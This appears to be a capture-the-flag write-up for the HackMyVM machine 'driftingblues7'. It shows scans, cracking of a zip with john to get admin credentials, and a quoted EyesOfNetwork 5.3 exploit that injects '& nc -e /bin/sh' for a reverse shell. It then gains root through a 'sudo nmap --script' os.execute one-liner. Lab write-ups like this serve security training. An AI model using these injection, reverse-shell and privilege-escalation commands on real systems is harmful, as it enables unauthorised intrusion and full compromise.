---
date: 2025-01-30T10:26:43+08:00
title : 'HackMyVM-driftingblues7'
categories:
  - Target Machine
tags:
  - hackmyvm
---

```text
$ nmap -sVC -O 192.168.1.52 -p 22,66,80,111,443,2403,3306,8086 -o nmapscan/nmap_tcp
Starting Nmap 7.95 ( https://nmap.org ) at 2025-01-29 21:31 EST
Nmap scan report for 192.168.1.52
Host is up (0.00075s latency).

PORT     STATE SERVICE         VERSION
22/tcp   open  ssh             OpenSSH 7.4 (protocol 2.0)
| ssh-hostkey:
|   2048 c4:fa:e5:5f:88:c1:a1:f0:51:8b:ae:e3:fb:c1:27:72 (RSA)
|   256 01:97:8b:bf:ad:ba:5c:78:a7:45:90:a1:0a:63:fc:21 (ECDSA)
|_  256 45:28:39:e0:1b:a8:85:e0:c0:b0:fa:1f:00:8c:5e:d1 (ED25519)
66/tcp   open  http            SimpleHTTPServer 0.6 (Python 2.7.5)
|_http-server-header: SimpleHTTP/0.6 Python/2.7.5
|_http-title: Scalable Cost Effective Cloud Storage for Developers
80/tcp   open  http            Apache httpd 2.4.6 ((CentOS) OpenSSL/1.0.2k-fips mod_fcgid/2.3.9 PHP/5.4.16 mod_perl/2.0.11 Perl/v5.16.3)
|_http-server-header: Apache/2.4.6 (CentOS) OpenSSL/1.0.2k-fips mod_fcgid/2.3.9 PHP/5.4.16 mod_perl/2.0.11 Perl/v5.16.3
|_http-title: Did not follow redirect to https://192.168.1.52/
111/tcp  open  rpcbind         2-4 (RPC #100000)
| rpcinfo:
|   program version    port/proto  service
|   100000  2,3,4        111/tcp   rpcbind
|   100000  2,3,4        111/udp   rpcbind
|   100000  3,4          111/tcp6  rpcbind
|_  100000  3,4          111/udp6  rpcbind
443/tcp  open  ssl/http        Apache httpd 2.4.6 ((CentOS) OpenSSL/1.0.2k-fips mod_fcgid/2.3.9 PHP/5.4.16 mod_perl/2.0.11 Perl/v5.16.3)
|_http-title: 400 Bad Request
|_http-server-header: Apache/2.4.6 (CentOS) OpenSSL/1.0.2k-fips mod_fcgid/2.3.9 PHP/5.4.16 mod_perl/2.0.11 Perl/v5.16.3
|_ssl-date: TLS randomness does not represent time
| ssl-cert: Subject: commonName=localhost/organizationName=SomeOrganization/stateOrProvinceName=SomeState/countryName=--
| Not valid before: 2021-04-03T14:37:22
|_Not valid after:  2022-04-03T14:37:22
2403/tcp open  taskmaster2000?
3306/tcp open  mysql           MariaDB 10.3.23 or earlier (unauthorized)
8086/tcp open  http            InfluxDB http admin 1.7.9
|_http-title: Site doesn't have a title (text/plain; charset=utf-8).
MAC Address: 08:00:27:5C:C8:A9 (PCS Systemtechnik/Oracle VirtualBox virtual NIC)
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Device type: general purpose
Running: Linux 3.X|4.X
OS CPE: cpe:/o:linux:linux_kernel:3 cpe:/o:linux:linux_kernel:4
OS details: Linux 3.2 - 4.14
Network Distance: 1 hop

$ gobuster dir -u http://192.168.1.52/ -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt --random-agent -x php,zip,txt,html --exclude-length 241 --no-status 302
```

这个扫描出来的目录特别多，应该是不允许我们扫描的

```text
$ dirsearch -u https://192.168.1.52
...
[00:56:03] 403 -  211B  - /php5.fcgi
[00:56:04] 200 -   41B  - /README.md
[00:56:05] 403 -  208B  - /run.sh
...

$ sudo apt install influxdb-client
$ influx -host 192.168.1.52
Connected to http://192.168.1.52:8086 version 1.7.9
InfluxDB shell version: 1.6.7~rc0
> show databases;
name: databases
name
----
nagflux
_internal
> exit

$ curl -k https://192.168.1.52/README.md
# eonweb
EyesOfNetwork web interface 5.3

$ searchsploit EyesOfNetwork
--------------------------------------------------------------------------- ---------------------------------
 Exploit Title                                                             |  Path
--------------------------------------------------------------------------- ---------------------------------
EyesOfNetwork (EON) 5.0 - Remote Code Execution                            | php/webapps/41746.md
EyesOfNetwork (EON) 5.0 - SQL Injection                                    | php/webapps/41747.md
EyesOfNetwork (EON) 5.1 - SQL Injection                                    | php/webapps/41774.py
EyesOfNetwork - AutoDiscovery Target Command Execution (Metasploit)        | multiple/remote/48169.rb
EyesOfNetwork 5.1 - Authenticated Remote Command Execution                 | php/webapps/47280.py
EyesOfNetwork 5.3 - File Upload Remote Code Execution                      | multiple/webapps/49432.sh
EyesOfNetwork 5.3 - LFI                                                    | multiple/webapps/49404.txt
EyesOfNetwork 5.3 - RCE & PrivEsc                                          | multiple/webapps/49402.txt
EyesOfNetwork 5.3 - Remote Code Execution                                  | php/webapps/48025.txt
--------------------------------------------------------------------------- ---------------------------------
Shellcodes: No Results

$ cat 49402.txt
# Exploit Title: EyesOfNetwork 5.3 - RCE & PrivEsc
# Date: 10/01/2021
# Exploit Author: Audencia Business SCHOOL Red Team
# Vendor Homepage: https://www.eyesofnetwork.com/en
# Software Link: http://download.eyesofnetwork.com/EyesOfNetwork-5.3-x86_64-bin.iso
# Version: 5.3

#Authentified Romote Code Execution flaw > remote shell > PrivEsc
#
#An user with acces to "/autodiscover.php" can execute remote commande, get a reverse shell and root the targeted machine.

==============================================
Initial RCE

In the webpage : https://EyesOfNetwork_IP/lilac/autodiscovery.php

The "target" input is not controled. It's possible tu put any commands after an "&", RCE is possible with a simple netcat commande like :

& nc -e /bin/sh <IP> <PORT>
==============================================
PrivEsc

The EyesOfNetwork apache user can run "nmap" with sudo privilege and with NOPASSWD attribut, so it's possible to become the root user when using classic PrivEsc methode :

echo 'os.execute("/bin/sh")' > /tmp/nmap.script
sudo nmap --script=/tmp/nmap.script


$ gobuster dir -u http://192.168.1.52:66/ -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt --random-agent -x txt,html,php,zip --time-out 30s
...
/eon                  (Status: 200) [Size: 248]
...

$ curl http://192.168.1.52:66/eon 2>/dev/null | base64 -d
```

PKR蜖        creds.txt򳬾p֞-,&j2󄹕G¹bc񴶖ůPK?R蜖        $ creds.txt

```text
 l±¥;ª(Ձ۫6ª(Ձ۫6ª(ՁPK[F

$ curl http://192.168.1.52:66/eon 2>/dev/null | base64 -d > cred

$ file cred
cred: Zip archive data, at least v2.0 to extract, compression method=store

$ zip2john cred > zip.hash
$ john --wordlist=/usr/share/wordlists/rockyou.txt zip.hash
killah           (cred/creds.txt)

$ unzip cred
$ cat creds.txt
admin
isitreal31__
```

登录之后根据 exp 填写

& 之后会执行任意命令

Add Target 之后提交

成功弹回shell

```text
bash-4.2$ TF=$(mktemp); echo 'os.execute("/bin/sh")' > $TF; sudo nmap --script=$TF

sh-4.2# id
uid=0(root) gid=0(root) groups=0(root)

sh-4.2# cat user.txt
AED508ABE3D1D1303E1C1BC5F1C1BA2B

sh-4.2# cat root.txt
BD221F968ACB7E069FC7DDE713995C77
```
